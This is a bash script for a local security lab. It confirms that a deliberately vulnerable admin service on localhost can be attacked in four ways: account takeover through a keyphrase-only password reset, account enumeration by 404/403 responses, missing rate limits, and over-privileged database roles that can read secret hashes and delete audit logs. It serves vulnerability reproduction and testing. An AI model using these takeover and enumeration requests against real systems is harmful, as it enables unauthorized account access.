#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の不備が実際に成立することを確かめる。
# 1件でも期待どおりでなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22580}"
ADMIN_PORT="${LAB_ADMIN_PORT:-22581}"
PUBLIC_URL="http://127.0.0.1:${PORT}"
ADMIN_URL="http://127.0.0.1:${ADMIN_PORT}"
SERVICE_ID="jusnity-order-admin-lab"
KEYPHRASE="lab-shared-keyphrase-demo"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

psql_q() {
  docker compose exec -T db psql -X -v ON_ERROR_STOP=1 -U postgres -d lab_order -t -A -c "$1"
}

# http <method> <url> <json-body-or-empty> [auth]  -> prints status; body in $TMP_DIR/body
http() {
  local method="$1" url="$2" body="$3" auth="${4:-}"
  local args=(-sS -o "$TMP_DIR/body" -w '%{http_code}' -m 5 -X "$method")
  if [[ -n "$body" ]]; then args+=(-H 'Content-Type: application/json' -d "$body"); fi
  if [[ -n "$auth" ]]; then args+=(-H "Authorization: Bearer ${auth}"); fi
  curl "${args[@]}" "$url"
}

echo "=== [0] Waiting for ${SERVICE_ID} (vulnerable-main) on ${PUBLIC_URL} and ${ADMIN_URL} ==="
for base in "$PUBLIC_URL" "$ADMIN_URL"; do
  ready_ok=0
  for _ in $(seq 1 40); do
    resp="$(curl -fsS -m 2 "${base}/ready" 2>/dev/null || true)"
    rc=0
    printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] and d.get("variant")=="vulnerable-main" else (2 if d.get("service")==sys.argv[1] else 1))' "$SERVICE_ID" 2>/dev/null || rc=$?
    if [[ "$rc" -eq 0 ]]; then
      ready_ok=1; break
    elif [[ "$rc" -eq 2 ]]; then
      fail "${SERVICE_ID} on ${base} responded with unexpected variant (expected vulnerable-main): ${resp}"
    fi
    sleep 1
  done
  [[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${base} (another service on this port?)"
done

echo "=== [1] Layer 1: admin password reset can be completed with only the shared keyphrase ==="
ATTACKER_SECRET="attacker-chosen-$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
code="$(http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"orders-admin\",\"keyphrase\":\"${KEYPHRASE}\",\"new_secret\":\"${ATTACKER_SECRET}\"}")"
[[ "$code" == "200" ]] || fail "keyphrase-only reset of orders-admin expected 200, got ${code}"
code="$(http POST "${ADMIN_URL}/admin/login" "{\"login_id\":\"orders-admin\",\"secret\":\"${ATTACKER_SECRET}\"}")"
[[ "$code" == "200" ]] || fail "login with the attacker-chosen secret expected 200 (takeover), got ${code}"
python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); sys.exit(0 if d.get("token") else 1)' "$TMP_DIR/body" \
  || fail "takeover login did not return a session token"
# 列挙できる：存在しないアカウントは 404、存在するが合言葉違いは 403
code="$(http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"no-such-admin\",\"keyphrase\":\"${KEYPHRASE}\",\"new_secret\":\"x\"}")"
[[ "$code" == "404" ]] || fail "reset of unknown account expected 404 (enumeration oracle), got ${code}"
code="$(http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"ops-admin\",\"keyphrase\":\"wrong-phrase\",\"new_secret\":\"x\"}")"
[[ "$code" == "403" ]] || fail "reset with wrong keyphrase for a known account expected 403, got ${code}"
# 無効化済みのアカウントでも再設定できる
code="$(http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"retired-admin\",\"keyphrase\":\"${KEYPHRASE}\",\"new_secret\":\"x2\"}")"
[[ "$code" == "200" ]] || fail "reset of a deactivated account expected 200 (no active check), got ${code}"
# 試行回数の制限がない：合言葉違いを何度も試しても 429 にならない
locked=0
for _ in $(seq 1 10); do
  c="$(http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"ops-admin\",\"keyphrase\":\"wrong-phrase\",\"new_secret\":\"x\"}")"
  if [[ "$c" == "429" ]]; then locked=1; break; fi
done
[[ "$locked" -eq 0 ]] || fail "expected no rate limiting on vulnerable main, but got 429"
echo "REPRODUCED [1]: keyphrase-only reset took over orders-admin; unknown/known accounts are distinguishable (404 vs 403); a deactivated account could be reset; 10 wrong attempts were never rate-limited."

echo "=== [2] Layer 2: the admin console is reachable from the public form entry ==="
code="$(http GET "${PUBLIC_URL}/admin/orgs" "" )"
[[ "$code" == "401" ]] || fail "public entry /admin/orgs expected 401 (reachable, needs session), got ${code}"
code="$(http GET "${PUBLIC_URL}/admin/me" "")"
[[ "$code" == "401" ]] || fail "public entry /admin/me expected 401 (reachable), got ${code}"
code="$(http POST "${PUBLIC_URL}/admin/reset" "{\"login_id\":\"ops-admin\",\"keyphrase\":\"wrong-phrase\",\"new_secret\":\"x\"}")"
[[ "$code" == "403" ]] || fail "public entry /admin/reset expected to be forwarded (403 on wrong keyphrase), got ${code}"
echo "REPRODUCED [2]: /admin/orgs, /admin/me and /admin/reset are all reachable through the public entry (${PORT})."

echo "=== [3] Layer 3: the integration DB role is over-privileged ==="
perm="$(docker compose exec -T api python3 - <<'PY'
import os, json, psycopg
out = {}
with psycopg.connect(os.environ["INTEGRATION_DATABASE_URL"], autocommit=True) as conn:
    for name, sql in [
        ("read_secret", "SELECT secret_sha256 FROM lab_admin_accounts LIMIT 1"),
        ("read_keyphrase", "SELECT shared_keyphrase FROM lab_recovery_config LIMIT 1"),
        ("update_orgs", "UPDATE lab_member_orgs SET phone = phone"),
        ("delete_logs", "DELETE FROM lab_reset_attempts WHERE FALSE"),
    ]:
        try:
            with conn.cursor() as cur:
                cur.execute(sql)
            out[name] = "allowed"
        except psycopg.Error as e:
            out[name] = f"denied:{e.sqlstate}"
print(json.dumps(out))
PY
)"
echo "$perm" | python3 -c 'import sys,json; d=json.loads(sys.stdin.read().strip().splitlines()[-1]); sys.exit(0 if all(v=="allowed" for v in d.values()) else 1)' \
  || fail "expected the integration role to be allowed every operation on vulnerable main, got ${perm}"
echo "REPRODUCED [3]: the integration role could read admin secret hashes and the shared keyphrase, and modify/delete other tables (${perm})."

echo "=== [4] Layer 4: reset attempts are not logged, old logs are rotated away, and the app role can delete logs ==="
start_cnt="$(psql_q "SELECT count(*) FROM lab_reset_attempts;")"
[[ "$start_cnt" =~ ^[0-9]+$ ]] || fail "could not read lab_reset_attempts (${start_cnt})"
for ph in a b c; do
  http POST "${ADMIN_URL}/admin/reset" "{\"login_id\":\"ops-admin\",\"keyphrase\":\"wrong-${ph}\",\"new_secret\":\"x\"}" >/dev/null
done
end_cnt="$(psql_q "SELECT count(*) FROM lab_reset_attempts;")"
[[ "$end_cnt" == "$start_cnt" ]] || fail "expected no new reset-attempt log rows on vulnerable main, but count changed ${start_cnt} -> ${end_cnt}"
old_logs="$(psql_q "SELECT count(*) FROM lab_reset_attempts WHERE logged_at < NOW() - INTERVAL '180 days';")"
[[ "$old_logs" == "0" ]] || fail "expected the 7-day rotation to have removed the 200/360-day seeds, got ${old_logs}"
tamper="$(docker compose exec -T api python3 - <<'PY'
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    try:
        conn.execute("DELETE FROM lab_reset_attempts")
        print("delete_allowed")
    except psycopg.Error as e:
        print(f"delete_denied:{e.sqlstate}")
    finally:
        conn.rollback()
PY
)"
[[ "$tamper" == "delete_allowed" ]] || fail "expected the app role to be able to delete reset-attempt logs on vulnerable main, got ${tamper}"
echo "REPRODUCED [4]: the ${start_cnt}->${end_cnt} unchanged count shows attempts are not logged; logs older than 7 days were deleted at startup; lab_app can DELETE logs."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
